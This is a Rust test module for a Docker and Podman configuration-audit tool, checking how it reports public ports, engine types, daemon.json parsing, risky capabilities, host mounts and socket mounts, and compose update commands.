        let services = parse_services(SERVICES);
        assert_eq!(
            services.iter().map(|s| (s.service.as_str(), s.ports.len(), s.ingress)).collect::<Vec<_>>(),
            vec![("shop_api", 1, true), ("shop_db", 1, true)]
        );
        // the port in host mode is one of the task's container, whose name changes with every update
        let task = Container {
            name: "shop_api.1.k2v9".into(),
            service: "shop_api".into(),
            running: true,
            ports: vec![port("0.0.0.0", 9000, 9000)],
            default_bound: vec![9000],
            ..Default::default()
        };
        let all: Vec<Container> = services.iter().cloned().chain([task.clone()]).collect();
        let f = exposure_findings(&all, None, BindDefaults::default());
        let open: Vec<&Finding> = f.iter().filter(|x| x.is_open()).collect();
        assert_eq!(
            open.iter().map(|x| x.key.as_str()).collect::<Vec<_>>(),
            vec!["public-port:shop_api:8080/tcp", "public-port:shop_api:9000/tcp"]
        );
        assert!(open[0].message.starts_with("Swarm service shop_api publishes 8080/tcp to everyone"), "{}", open[0].message);
        assert!(
            details(open[0]).contains("docker service update --publish-rm 80 shop_api"),
            "the port in the container: {}",
            details(open[0])
        );
        assert!(details(open[0]).contains("docker service update --label-add sq-firewall-exception=8080 shop_api"));
        assert!(details(open[1]).contains("--container-label-add sq-firewall-exception=9000 shop_api"));
        assert!(open.iter().all(|x| x.fix.is_none()), "no default bind for Swarm");
        assert!(f.iter().any(|x| x.message.contains("public on purpose (sq-firewall-exception): shop_db 5432")));

        // on a worker nobody names the service, but Docker listens on its port
        let listener = |process: &str, addr: &str, port: u16| Listener {
            proto: "tcp".into(),
            addr: addr.into(),
            port,
            process: process.into(),
            pid: 0,
        };
        let listeners = [
            listener("dockerd", "*", 8080),
            listener("dockerd", "*", 7946),
            listener("docker-proxy", "0.0.0.0", 9000),
            listener("dockerd", "127.0.0.1", 9323),
            listener("nginx", "0.0.0.0", 80),
        ];
        let mesh = unclaimed_ports(&listeners, std::slice::from_ref(&task), &daemon_ports(None, &[])).expect("mesh");
        assert_eq!(mesh.ports.iter().map(|p| p.host_port).collect::<Vec<_>>(), vec![8080], "9000 is the task's, 7946 Swarm's own");
        let f = exposure_findings(&[mesh], None, BindDefaults::default());
        assert_eq!((f[0].key.as_str(), f[0].level), ("public-port:swarm:8080/tcp", sys::Level::Warn));
        assert!(
            f[0].message.starts_with("a Swarm service publishes 8080/tcp to everyone")
                && details(&f[0]).contains("docker service ls on a manager")
        );
        assert!(unclaimed_ports(&listeners[2..], &[task], &[]).is_none());
    }

    #[test]
    fn test_port_ranges_are_one_finding() {
        let ports: Vec<PortBinding> =
            (10_000..=10_100).flat_map(|p| ["0.0.0.0", "::"].map(|ip| PortBinding { proto: "udp".into(), ..port(ip, p, p) })).collect();
        let turn = Container { name: "turn".into(), running: true, ports, ..Default::default() };
        let f = exposure_findings(std::slice::from_ref(&turn), None, BindDefaults::default());
        let open: Vec<&Finding> = f.iter().filter(|x| x.is_open()).collect();
        assert_eq!(open.iter().map(|x| x.key.as_str()).collect::<Vec<_>>(), vec!["public-port:turn:10000-10100/udp"]);
        assert!(
            details(open[0]).contains("-p 127.0.0.1:10000-10100:10000-10100/udp")
                && details(open[0]).contains("sq-firewall-exception=10000-10100")
        );
        let marked = Container { exception_label: Some("10000-10100".into()), ..turn };
        assert!(!exposure_findings(&[marked], None, BindDefaults::default()).iter().any(|x| x.is_open()), "that label works");
    }

    // ---- F13: which Docker is it? ---------------------------------------------------------------------------------

    #[test]
    fn test_which_engine() {
        let info = |json: &str| parse_info(json).expect("info");
        // `docker info --format '{{json .}}'`, shortened
        let debian = info(
            r#"{"ServerVersion":"26.1.5+dfsg1","LiveRestoreEnabled":true,"Name":"vps","DockerRootDir":"/var/lib/docker",
                "SecurityOptions":["name=apparmor","name=seccomp,profile=builtin"],"Swarm":{"LocalNodeState":"active","ControlAvailable":true}}"#,
        );
        assert_eq!((debian.number(), debian.live_restore, debian.swarm, debian.swarm_manager), (Some((26, 1)), true, true, true));
        let rootless = info(
            r#"{"ServerVersion":"29.10.2","DockerRootDir":"/home/ann/.local/share/docker","SecurityOptions":["name=seccomp,profile=builtin","name=rootless"],
                "Swarm":{"LocalNodeState":"inactive"}}"#,
        );
        let snap = info(r#"{"ServerVersion":"28.4.0","DockerRootDir":"/var/snap/docker/common/var-lib-docker","SecurityOptions":[]}"#);
        // `podman info` through podman-docker, and Podman behind Docker's socket
        let podman = info(
            r#"{"host":{"hostname":"vps","security":{"apparmorEnabled":true,"rootless":true}},"store":{"graphRoot":"/home/ann/.local/share/containers/storage"},
                "version":{"Version":"5.4.2","APIVersion":"5.4.2"}}"#,
        );
        let api = info(
            r#"{"ServerVersion":"5.4.2","DockerRootDir":"/var/lib/containers/storage","SecurityOptions":["name=seccomp,profile=default"]}"#,
        );
        assert!(podman.podman && podman.has("rootless") && podman.has("apparmor") && api.podman && !debian.podman);
        // no daemon: before Docker 28 the command says so in JSON and ends with exit code 0
        assert_eq!(
            parse_info(r#"{"ID":"","ServerVersion":"","ServerErrors":["Cannot connect to the Docker daemon"],"ClientInfo":{}}"#),
            None
        );
        assert_eq!((parse_info(""), parse_info("null")), (None, None));

        assert_eq!(engine_of(Some(&debian), false, false), Engine::System);
        assert_eq!(engine_of(Some(&rootless), false, false), Engine::Rootless);
        assert_eq!(engine_of(Some(&snap), false, true), Engine::Snap);
        assert_eq!(engine_of(Some(&DaemonInfo { root_dir: "/mnt/data".into(), ..snap }), false, true), Engine::Snap, "moved data");
        assert_eq!((engine_of(Some(&podman), true, false), engine_of(Some(&api), false, false)), (Engine::Podman, Engine::Podman));
        assert_eq!(
            (engine_of(None, true, false), engine_of(None, false, true), engine_of(None, false, false)),
            (Engine::Podman, Engine::Snap, Engine::System)
        );

        // each with its own file and its own way to restart
        assert_eq!(config_path(Engine::System, &Dockerd::default()), DAEMON_JSON);
        assert_eq!(config_path(Engine::System, &started("dockerd --config-file=/srv/docker.json")), "/srv/docker.json");
        assert_eq!(config_path(Engine::Snap, &Dockerd::default()), "/var/snap/docker/current/config/daemon.json");
        assert!(config_path(Engine::Rootless, &Dockerd::default()).ends_with("/docker/daemon.json"));
        assert_eq!(config_path(Engine::Podman, &Dockerd::default()), "");
        assert_eq!(Engine::Rootless.restart_cmd(true), "systemctl --user restart docker");
        assert!(Engine::Snap.restart_cmd(true).ends_with("snap restart docker.dockerd"));
        assert!(
            Engine::System.restart_cmd(true).ends_with("systemctl restart docker")
                && Engine::System.restart_cmd(false).ends_with("service docker restart")
        );
        assert_eq!(Engine::Rootless.cli("restart web"), "docker restart web", "root would ask another Docker");
    }

    #[test]
    fn test_review_of_other_engines() {
        let web = Container {
            name: "web".into(),
            running: true,
            restart: "no".into(),
            driver: "json-file".into(),
            ports: vec![port("0.0.0.0", 9000, 80)],
            ..Default::default()
        };
        // Podman: nothing about daemon.json, log limits or restart policies; its ports go past ufw as well
        let mut s = state(None, Some(vec![Container { podman: true, default_bound: vec![9000], ..web.clone() }]));
        (s.engine, s.version) = (Engine::Podman, Some((5, 4)));
        let f = review(&s);
        assert!(f[0].unchecked && f[0].message.contains("is Podman"), "{:?}", f);
        assert_eq!(
            f.iter().filter(|x| x.is_open()).map(|x| x.key.as_str()).collect::<Vec<_>>(),
            vec!["public-port:web:9000/tcp"],
            "{:?}",
            f
        );
        let public = f.iter().find(|x| x.is_open()).unwrap();
        assert!(
            public.message.ends_with("(Podman's ports aren't filtered by ufw)") && public.fix.is_none(),
            "there is no daemon.json to set"
        );
        assert!(render_show(&s).contains("Podman 5.4") && !render_show(&s).contains("not present"));
        s.containers = None;
        s.running = false;
        assert!(review(&s).iter().all(|x| x.unchecked), "{:?}", review(&s));

        // rootless: its ports are ordinary listeners, its settings are the user's
        let mut s = state(None, Some(vec![web]));
        (s.engine, s.config_path, s.iptables_off, s.system_too) =
            (Engine::Rootless, "/home/ann/.config/docker/daemon.json".into(), true, true);
        let f = review(&s);
        assert!(f.iter().any(|x| x.unchecked && x.message.contains("the system's own Docker runs too")));
        assert!(
            !f.iter().any(|x| x.key.starts_with("public-port:"))
                && f.iter().any(|x| x.message.contains("passes through the host firewall"))
        );
        assert!(f.iter().any(|x| x.message.contains("/home/ann/.config/docker/daemon.json")));
        assert!(plain(&render_show(&s)).contains("the system's own Docker (run sq as root)"));
        let policy = f.iter().find(|x| x.key == "no-restart-policy:web").and_then(|x| x.fix.clone());
        assert_eq!(policy.as_deref(), Some("docker update --restart unless-stopped web"), "sudo docker would be the system's");

        // the docker command alone, or the socket of the machine around this container: nothing here to judge
        let s = DockerState { installed: true, client_only: true, ..Default::default() };
        assert!(review(&s).len() == 1 && !review(&s)[0].is_open() && render_show(&s).contains("only the docker command"));
        let s = DockerState { installed: true, outside: Some("vps1".into()), ..Default::default() };
        assert!(review(&s).len() == 1 && review(&s)[0].unchecked && review(&s)[0].message.contains("vps1"));

        // the rootless Docker of another user is not "no Docker here"
        for (installed, client_only, lines) in [(false, false, 1), (true, true, 1), (true, false, 0)] {
            let s = DockerState { installed, client_only, rootless_of: vec!["ann".into()], ..Default::default() };
            assert!(plain(&render_show(&s)).contains("rootless Docker of ann (run sq as that user)"));
            let f = review(&s);
            assert!(f.iter().any(|x| x.unchecked && x.message.contains("rootless Docker of ann runs here")), "{:?}", f);
            assert!(lines == 0 || f.len() == lines, "{:?}", f);
            assert!(!f.iter().any(|x| x.message.contains("not installed")), "{:?}", f);
        }

        // the docker command of this account goes somewhere else: that is said, and how to reach the one that was judged
        let place = "unix:///home/ann/.docker/desktop/docker.sock";
        let s = DockerState { installed: true, running: true, elsewhere: Some(place.into()), ..Default::default() };
        let f = review(&s);
        assert!(f[0].message.contains(place) && f[0].message.contains("this is about the system's own"), "{:?}", f);
        assert!(!f[0].is_open() && f[0].message.ends_with("export DOCKER_HOST=unix:///var/run/docker.sock"), "{:?}", f);
        assert!(plain(&render_show(&s)).contains(&format!("the Docker your docker command leads to ({})", place)));
    }

    #[test]
    fn test_where_the_docker_command_leads() {
        let never = || -> Option<DaemonInfo> { panic!("the address says it: nothing to ask") };
        let to = |endpoint: &str, uid: u32| leads_to(endpoint, uid, "vps", &never);
        assert_eq!((to("", 1000), to("unix://", 1000)), (LeadsTo::System, LeadsTo::System));
        assert_eq!((to("unix:///var/run/docker.sock", 1000), to("unix:///run/docker.sock", 0)), (LeadsTo::System, LeadsTo::System));
        for own in ["unix:///run/user/1000/docker.sock", "unix:///run/user/1000/podman/podman.sock"] {
            assert_eq!(to(own, 1000), LeadsTo::Own, "{}", own);
        }
        assert_eq!((to("unix:///run/podman/podman.sock", 0), to("unix:///run/user/0/docker.sock", 0)), (LeadsTo::Own, LeadsTo::Own));
        for far in ["ssh://admin@db1.example.com", "tcp://10.0.0.7:2376", "tcp://db1:2375", "db1:2375", "http://db1"] {
            assert_eq!(to(far, 1000), LeadsTo::Elsewhere, "{}", far);
        }
        // a forwarded port looks like this server
        for near in ["tcp://127.0.0.1:2375", "tcp://localhost:23750", "tcp://[::1]:2375"] {
            assert_eq!(to(near, 1000), LeadsTo::Elsewhere, "{}", near);
        }

        // any other socket: what is behind it decides
        let info = |host: &str, security: &[&str]| DaemonInfo {
            version: "29.1.0".into(),
            host: host.into(),
            security: Some(security.iter().map(|s| s.to_string()).collect()),
            ..Default::default()
        };
        let behind = |endpoint: &str, uid: u32, says: Option<DaemonInfo>| leads_to(endpoint, uid, "vps", &|| says.clone());
        let desktop = "unix:///home/ann/.docker/desktop/docker.sock";
        assert_eq!(behind(desktop, 1000, Some(info("docker-desktop", &["name=seccomp,profile=unconfined"]))), LeadsTo::Elsewhere);
        assert_eq!(behind(desktop, 1000, None), LeadsTo::Elsewhere, "it is not running");
        assert_eq!(behind("unix:///run/docker-ci.sock", 1000, Some(info("vps", &["name=apparmor"]))), LeadsTo::Elsewhere, "a second one");
        let by_hand = "unix:///home/ann/.docker/run/docker.sock";
        assert_eq!(behind(by_hand, 1000, Some(info("vps", &["name=rootless"]))), LeadsTo::Own);
        assert_eq!(behind(by_hand, 1000, Some(info("lima-docker", &["name=rootless"]))), LeadsTo::Elsewhere, "in a virtual machine");
        // root looks into the Docker of a user: its settings are not in root's home
        assert_eq!(behind("unix:///run/user/1000/docker.sock", 0, Some(info("vps", &["name=rootless"]))), LeadsTo::Elsewhere);

        let note = elsewhere_note("ssh://db1.example.com");
        assert!(note.contains("the system's own. So that the docker commands named here") && !note.contains("  "), "{}", note);
    }

    // ---- 3.5: compose files, capabilities, an empty daemon.json, Docker in Docker -----------------------------------

    #[test]
    fn test_the_compose_entry_of_a_port() {
        // compose v1 wrote the names as given: never a file in the folder sq runs in
        assert_eq!(compose_files("docker-compose.yml, /srv/b/prod.yml", "/srv/app/"), "/srv/app/docker-compose.yml,/srv/b/prod.yml");
        assert_eq!(compose_files("../app/docker-compose.yml", "/srv/app"), "/srv/app/docker-compose.yml");
        assert_eq!(compose_files("docker-compose.yml", ""), "", "its folder isn't known: not looked up at all");
        let c = parse_inspect(
            r#"[{"Name":"/a","State":{"Running":true},"HostConfig":{},"Config":{"Labels":{"com.docker.compose.project.config_files":"docker-compose.yml",
                "com.docker.compose.project.working_dir":"/srv/app","com.docker.compose.service":"web"}}}]"#,
        );
        assert_eq!(c[0].compose, Some(("/srv/app/docker-compose.yml".into(), "web".into())));

        // two files publish the same host port: the entry that fits the binding counts, not the first one
        let entry = |file: &str, spec: &str| compose_ports(&format!("services:\n  web:\n    ports:\n      - {}\n", spec), file, "web");
        let mut entries = entry("/base.yml", "\"8080:3000\" # sq-firewall-exception: old");
        entries.extend(entry("/prod.yml", "\"8080:80\""));
        let find = |p: &PortBinding| find_entry(&entries, p).map(|e| (e.file.as_str(), e.exception));
        assert_eq!(find(&port("0.0.0.0", 8080, 80)), Some(("/prod.yml", false)), "the marker belongs to the other entry");
        assert_eq!(find(&port("0.0.0.0", 8080, 3000)), Some(("/base.yml", true)));
        assert_eq!(find(&port("0.0.0.0", 9999, 80)), None);
        let mut entries = entry("/a.yml", "\"127.0.0.1:5432:5432\" # sq-firewall-exception");
        entries.extend(entry("/a.yml", "\"10.0.0.5:5432:5432\""));
        assert_eq!(find_entry(&entries, &port("10.0.0.5", 5432, 5432)).map(|e| e.exception), Some(false), "one entry per address");
        assert_eq!(find_entry(&entries, &port("127.0.0.1", 5432, 5432)).map(|e| e.exception), Some(true));
        // equal in everything else: a marker anywhere counts
        let mut entries = entry("/base.yml", "\"8080:80\" # sq-firewall-exception");
        entries.extend(entry("/prod.yml", "\"8080:80\""));
        assert_eq!(find_entry(&entries, &port("0.0.0.0", 8080, 80)).map(|e| e.exception), Some(true));
    }

    #[test]
    fn test_an_empty_daemon_json() {
        let empty = json!({});
        for text in ["", " \n\t", "{}", "null", "\u{feff}{}"] {
            assert_eq!(parse_daemon_json(text, Some((29, 10))), Ok(empty.clone()), "{:?}", text);
        }
        assert_eq!(parse_daemon_json("", None), Ok(empty));
        assert!(parse_daemon_json("\n", Some((20, 10))).unwrap_err().starts_with("empty, which Docker 20.10 does not accept"));
        assert_eq!(parse_daemon_json("[]", None), Err("not a JSON object".into()));
        assert!(parse_daemon_json("{\"ip\": }", None).unwrap_err().starts_with("not valid JSON"));
    }

    #[test]
    fn test_docker_in_docker() {
        let status = |uid: u32, pids: &str| format!("Name:\tdockerd\nUid:\t{0}\t{0}\t{0}\t{0}\nNSpid:\t{1}\n", uid, pids);
        assert_eq!(process_owner(&status(0, "812")), Some((0, 1)));
        assert_eq!(process_owner(&status(0, "99120\t27")), Some((0, 2)), "a dockerd inside a container has a second process id");
        assert_eq!(process_owner(&status(1000, "5120")), Some((1000, 1)), "rootless");
        assert_eq!(process_owner("Name:\tx\nUid:\t0\t0\t0\t0\n"), Some((0, 1)), "an old kernel without NSpid");
        assert_eq!(process_owner(""), None);
    }

    // ---- section 5 item 7: rights, memory, versions ---------------------------------------------------------------

    #[test]
    fn test_rights_of_containers() {
        let c = |name: &str| Container { name: name.into(), running: true, restart: "always".into(), ..Default::default() };
        let caps = |name: &str, list: &[&str]| Container { caps: list.iter().map(|x| x.to_string()).collect(), ..c(name) };
        let bind =
            |source: &str, rw: bool| Mount { kind: "bind".into(), source: source.into(), target: "/x".into(), rw, ..Default::default() };
        let mounts = |name: &str, list: Vec<Mount>| Container { mounts: list, ..c(name) };
        let rights = |c: Container| {
            let f = review(&state(Some(json!({"log-driver": "journald"})), Some(vec![c])));
            let open: Vec<(String, sys::Level)> = f.iter().filter(|x| x.is_open()).map(|x| (x.key.clone(), x.level)).collect();
            (open, f.into_iter().map(|x| x.message).collect::<Vec<_>>().join("\n"))
        };
        let warned = |key: &str| vec![(key.to_string(), sys::Level::Warn)];

        assert_eq!(rights(caps("dev", &["SYS_MODULE", "NET_ADMIN"])).0, warned("capabilities:dev:SYS_MODULE"));
        assert_eq!(rights(caps("dev", &["ALL"])).0, warned("capabilities:dev:ALL"));
        assert_eq!(rights(caps("dev", &["DAC_READ_SEARCH", "SYS_ADMIN"])).0, warned("capabilities:dev:DAC_READ_SEARCH,SYS_ADMIN"));
        assert!(rights(caps("trace", &["SYS_PTRACE"])).0.is_empty(), "its own processes only");
        assert_eq!(rights(Container { host_pid: true, ..caps("trace", &["SYS_PTRACE"]) }).0, warned("capabilities:trace:SYS_PTRACE"));
        let (open, text) = rights(Container { host_network: true, ..caps("vpn", &["NET_ADMIN"]) });
        assert!(
            open.is_empty() && text.contains("can change this server's firewall and routes (NET_ADMIN with the host network): vpn"),
            "{}",
            text
        );
        let (open, text) = rights(Container { pod: true, privileged: true, ..c("k8s_proxy") });
        assert!(open.is_empty() && text.contains("Kubernetes runs 1 container(s) here"), "{}", text);
        let (open, text) = rights(Container { privileged: true, ..c("buildx_buildkit_main0") });
        assert!(open.is_empty() && text.contains("privileged, as every BuildKit builder is: buildx_buildkit_main0"), "{}", text);
        // privileged covers all of it: one line
        assert_eq!(rights(Container { privileged: true, ..caps("root", &["ALL"]) }).0, warned("privileged:root"));

        // writable folders of the server matter when root writes there
        assert_eq!(rights(mounts("agent", vec![bind("/etc", true), bind("/srv/agent", true)])).0, warned("host-mount:agent:/etc"));
        assert_eq!(rights(mounts("agent", vec![bind("/root/", true), bind("/", true)])).0, warned("host-mount:agent:/,/root"));
        assert_eq!(rights(mounts("sync", vec![bind("/home/ann/.ssh", true)])).0, warned("host-mount:sync:/home/ann/.ssh"));
        let user = Container { user: "1000:1000".into(), ..mounts("agent", vec![bind("/home/ann", true)]) };
        assert!(rights(user).0.is_empty());
        let remapped = Container { uid: Some(100_000), ..mounts("agent", vec![bind("/etc", true)]) };
        assert!(rights(remapped).0.is_empty(), "root in the container is an ordinary user out here");
        // node exporters and log shippers read the system: common, and nothing to do
        let exporter = mounts("exporter", vec![bind("/", false), bind("/sys", false), bind("/etc/localtime", false)]);
        let (open, text) = rights(Container { user: "nobody".into(), ..exporter.clone() });
        assert!(open.is_empty() && text.contains("mounted, read-only or for an ordinary user: exporter /"), "{}", text);
        assert!(
            !rights(mounts("web", vec![bind("/etc/localtime", false), bind("/srv/web", true), bind("/var/log", true)]))
                .1
                .contains("mounted")
        );

        // the Docker socket: a warning on a container the internet reaches
        let sock = Container {
            docker_sock: true,
            ports: vec![port("0.0.0.0", 443, 443)],
            ..mounts("proxy", vec![bind("/var/run/docker.sock", true)])
        };
        assert_eq!(rights(sock.clone()).0, warned("docker-socket:proxy"));
        let (open, text) = rights(Container { ports: vec![], ..sock });
        assert!(open.is_empty() && text.contains("Docker socket mounted (root on this server): proxy"));
        // ... which root finds in a mounted folder too, and :ro does not keep it from taking commands
        for source in ["/", "/run", "/var/run/"] {
            let (open, text) = rights(mounts("monitor", vec![bind(source, false)]));
            assert!(open.is_empty() && text.contains("Docker socket mounted (root on this server): monitor"), "{}", text);
            assert!(!text.contains("important folders"), "one line per container: {}", text);
        }
        let public = Container { ports: vec![port("0.0.0.0", 8080, 8080)], ..mounts("monitor", vec![bind("/var/run", false)]) };
        assert_eq!(rights(public).0.last(), warned("docker-socket:monitor").last());
        assert_eq!(rights(mounts("monitor", vec![bind("/run", true)])).0, warned("host-mount:monitor:/run"));
        assert!(!rights(Container { user: "nobody".into(), ..exporter }).1.contains("Docker socket"), "the socket is closed to it");

        // no memory limit: common, one line for all
        let (open, text) = rights(c("web"));
        assert!(open.is_empty() && text.contains("no memory limit: web"), "{}", text);
        assert!(!rights(Container { memory_limit: 1 << 30, ..c("web") }).1.contains("no memory limit"));
    }

    #[test]
    fn test_versions_without_fixes() {
        // `dpkg-query -W -f='${db:Status-Status} ${Package}\n' docker-ce docker.io moby-engine`: a removed package is still listed
        assert_eq!(parse_source("config-files docker-ce\ninstalled docker.io\n"), Source::Distribution);
        assert_eq!(
            (parse_source("installed docker-ce\n"), parse_source("installed moby-engine\n")),
            (Source::Docker, Source::Distribution)
        );
        assert_eq!((parse_source("not-installed docker.io\n"), parse_source("")), (Source::Copied, Source::Copied));

        let mut s = state(Some(json!({"log-driver": "journald"})), Some(vec![]));
        let old = |s: &DockerState| review(s).into_iter().find(|x| x.key == "engine-unsupported");
        (s.version, s.source) = (Some((26, 1)), Source::Docker);
        let f = old(&s).expect("docker-ce 26.1");
        assert_eq!((f.level, f.fix.as_deref()), (sys::Level::Warn, Some("sq linux updates upgrade")));
        s.source = Source::Copied;
        assert!(old(&s).is_some_and(|f| f.fix.is_none()), "nothing for apt to upgrade");
        s.source = Source::Distribution;
        assert!(old(&s).is_none(), "Debian repairs its own docker.io");
        (s.version, s.source) = (Some((29, 0)), Source::Docker);
        assert!(old(&s).is_none());
        (s.version, s.engine) = (Some((20, 10)), Engine::Snap);
        assert!(old(&s).is_none(), "the snap follows by itself");
    }

    // ---- the second review ----------------------------------------------------------------------------------------

    #[test]
    fn test_undo_names_the_ports_it_opens() {
        // `update --bind local --restart yes`, then `docker run -p 5432:5432`: the old file has no default bind
        let db = Container {
            name: "db".into(),
            running: true,
            restart: "always".into(),
            network: "bridge".into(),
            ports: vec![port("127.0.0.1", 5432, 5432)],
            default_bound: vec![5432],
            ..Default::default()
        };
        let api = Container { name: "api".into(), ports: vec![port("0.0.0.0", 9000, 9000)], default_bound: vec![9000], ..db.clone() };
        let shop =
            Container { name: "shop".into(), network: "shop_default".into(), ports: vec![port("127.0.0.1", 8080, 80)], ..db.clone() };
        let shop = Container { default_bound: vec![8080], ..shop };
        let local = json!({"ip": "127.0.0.1", "default-network-opts": {"bridge": {NET_BIND_OPT: "127.0.0.1"}}});
        let undo = |now: &Value, old: Option<&Value>| {
            let list = vec![db.clone(), api.clone(), shop.clone()];
            UndoRestart(state(Some(now.clone()), Some(list))).bind_effect(old).iter().map(|l| plain(l)).collect::<Vec<_>>().join("\n")
        };
        let text = undo(&local, None);
        assert!(text.starts_with("⚠ these ports are on 127.0.0.1 only through the default bind") && !text.contains("9000"), "{}", text);
        assert!(text.replace('\n', " ").contains("db 5432 (postgres), shop 8080"), "{}", text);
        // an older sq set the default for docker run only: compose keeps its ports
        let text = undo(&json!({"ip": "127.0.0.1"}), Some(&json!({})));
        assert!(text.contains("db 5432 (postgres)") && !text.contains("shop 8080"), "{}", text);
        // the other way round: back to local
        let text = undo(&json!({}), Some(&local));
        assert!(text.contains("reachable from this host only: api 9000") && !text.contains("db 5432"), "{}", text);
        // the same default as now: nothing moves
        assert_eq!((undo(&local, Some(&local)), undo(&json!({}), Some(&json!({"log-opts": {}})))), (String::new(), String::new()));
    }

    #[test]
    fn test_a_file_put_back_with_its_old_date() {
        // `history undo` and `mv` keep the date of a file: for Docker it is new all the same
        let dir = std::env::temp_dir().join(format!("sq-docker-date-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("daemon.json");
        std::fs::write(&path, "{}").unwrap();
        let file = std::fs::File::options().write(true).open(&path).unwrap();
        file.set_modified(std::time::UNIX_EPOCH + Duration::from_secs(1_000_000_000)).unwrap();
        let changed = changed_at(&path.to_string_lossy()).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        assert!(changed + 600 > sys::epoch_now() && changed_at("/no/such/file").is_none(), "{}", changed);
    }

    /// The labels of a project started with `docker compose -p <project> -f … --env-file …`.
    fn project(files: &str, project: &str, env: &str) -> Container {
        let json = json!([{"Name": "/web", "State": {"Running": true}, "HostConfig": {}, "Config": {"Labels": {
            "com.docker.compose.project.config_files": files, "com.docker.compose.project.working_dir": "/srv/shop",
            "com.docker.compose.project": project, "com.docker.compose.project.environment_file": env,
            "com.docker.compose.service": "web"}}}]);
        parse_inspect(&json.to_string()).remove(0)
    }

    #[test]
    fn test_compose_commands_as_the_project_was_started() {
        // the way everybody does it: nothing to add
        let mut c = project("/srv/shop/compose.yml", "shop", "");
        assert_eq!(c.compose_in(&["pull", "up -d"]), "in /srv/shop: docker compose pull && docker compose up -d");
        // `docker compose -f compose.yml -f compose.prod.yml`, as Docker's documentation recommends it for production
        c = project("/srv/shop/compose.yml,/srv/shop/compose.prod.yml", "shop", "/srv/shop/.env");
        let there = |names: &[&str]| names.iter().map(|n| format!("/srv/shop/{}", n)).collect::<Vec<_>>();
        c.other_files = takes_other_files(&c.compose.as_ref().unwrap().0, "/srv/shop", &there(&["compose.yml"]));
        assert_eq!(c.compose_cmd("up -d"), "docker compose -f compose.yml -f compose.prod.yml up -d");
        // another name, another file with variables, files elsewhere
        c = project("/srv/base/compose.yml,/srv/shop/my prod.yml", "shop-live", "/srv/shop/.env,/srv/shop/prod.env");
        c.other_files = true;
        assert_eq!(
            c.compose_cmd("up -d"),
            "docker compose -p shop-live -f /srv/base/compose.yml -f 'my prod.yml' --project-directory /srv/shop --env-file .env \
             --env-file prod.env up -d"
        );
        assert_eq!(
            (default_project("/srv/My Shop.v2"), default_project("/opt/_app-1/"), default_project("")),
            ("myshopv2".into(), String::new(), String::new())
        );
        assert_eq!(default_project("/opt/_app-1"), "app-1");

        // which files plain `docker compose` takes in that folder
        let other = |files: &str, names: &[&str]| takes_other_files(files, "/srv/shop/", &there(names));
        assert!(!other("/srv/shop/docker-compose.yml", &["docker-compose.yml"]));
        assert!(!other("/srv/shop/compose.yml,/srv/shop/compose.override.yml", &["compose.yml", "compose.override.yml"]));
        assert!(other("/srv/shop/compose.yml", &["compose.yml", "compose.override.yml"]), "started without the developer's settings");
        assert!(other("/srv/shop/docker-compose.yml", &["compose.yaml", "docker-compose.yml"]), "the first name wins");
        assert!(other("/srv/shop/prod.yml", &["compose.yml"]) && other("/srv/shop/compose.yml", &[]), "not to be seen: say it");

        // each place that prints one: a public port, an old image, a container without a log limit, a port without an address
        let now = 1_800_000_000;
        let web = Container {
            other_files: true,
            driver: "json-file".into(),
            ports: vec![port("0.0.0.0", 9000, 9000), port("0.0.0.0", 443, 443)],
            default_bound: vec![9000, 443],
            network: "shop_default".into(),
            image: "acme/web:1".into(),
            image_built: Some(now - 400 * DAY),
            ..project("/srv/shop/compose.yml,/srv/shop/prod.yml", "shop", "")
        };
        let both =
            json!({"log-opts": {"max-size": "10m"}, "ip": "127.0.0.1", "default-network-opts": {"bridge": {NET_BIND_OPT: "127.0.0.1"}}});
        let mut s = state(Some(both), Some(vec![web]));
        s.now = now;
        let f = review(&s);
        let command = "docker compose -f compose.yml -f prod.yml up -d";
        for key in ["public-port:web:9000/tcp", "old-image:acme/web:1", "containers-without-log-limit", "unpinned-port:web"] {
            let x = f.iter().find(|x| x.key == key).unwrap_or_else(|| panic!("{} in {:#?}", key, f));
            assert!(details(x).contains("in /srv/shop: ") && details(x).contains(command), "{}: {}", key, details(x));
        }
    }

    // ---- what to run for an old image --------------------------------------------------------------------------------

    /// A running container of the compose project `shop` in /srv/shop, with an image that is `days` old.
    fn of_shop(service: &str, image: &str, days: i64, env: &[&str]) -> Container {
        let json = json!([{"Id": format!("id-{}", service), "Name": format!("/shop-{}-1", service), "Image": "sha256:mine",
            "State": {"Running": true, "Status": "running"}, "HostConfig": {"NetworkMode": "shop_default"},
            "Config": {"Image": image, "Env": env, "Labels": {
                "com.docker.compose.project.config_files": "/srv/shop/compose.yml", "com.docker.compose.project.working_dir": "/srv/shop",
                "com.docker.compose.project": "shop", "com.docker.compose.service": service, "com.docker.compose.version": "2.40.0"}}}]);
        Container { image_built: Some(1_800_000_000 - days * DAY), ..parse_inspect(&json.to_string()).remove(0) }
    }

    /// The gray lines below the finding with this key.
    fn advice(list: &[Container], key: &str) -> Vec<String> {
        let f = review_images(list, 1_800_000_000);
        let found = f.iter().find(|x| x.key == key).unwrap_or_else(|| panic!("{} in {:#?}", key, f));
        found.details.iter().map(|l| plain(l)).collect()
    }

    #[test]
    fn test_a_new_image_for_one_service() {
        // only the one with the old image: the bare command would give the database its newer image as well
        let mut db = of_shop("db", "postgres:17", 10, &["PG_MAJOR=17"]);
        let web = of_shop("web", "nginx:1.27", 400, &[]);
        let lines = advice(&[db.clone(), web.clone()], "old-image:nginx:1.27");
        let run = "in /srv/shop: docker compose pull web && docker compose up -d --no-deps web (volumes stay, files written inside the \
                   container are lost)";
        assert_eq!(lines[1..2], [run], "{:#?}", lines);
        // two services with the same image, and another project: a line for each project
        let worker = of_shop("mail worker", "nginx:1.27", 400, &[]);
        let blog = Container { project: "blog".into(), project_dir: "/srv/blog".into(), id: "blog".into(), ..web.clone() };
        let lines = advice(&[worker, web.clone(), blog], "old-image:nginx:1.27");
        assert!(lines[1].starts_with("in /srv/blog: docker compose pull web && "), "{:#?}", lines);
        assert!(lines[2].contains(" pull 'mail worker' web && docker compose up -d --no-deps 'mail worker' web ("), "{:#?}", lines);

        // these live in the network of the one that goes away: compose starts its own ones again when it is told their
        // names, the others have to be created again
        let vpn = of_shop("vpn", "qmcgaw/gluetun:v3", 400, &[]);
        let shares = |c: Container| Container { network: "container:id-vpn".into(), ..c };
        let torrent = shares(of_shop("torrent", "x/torrent:1", 5, &[]));
        let off = Container { running: false, ..shares(of_shop("off", "x/off:1", 5, &[])) };
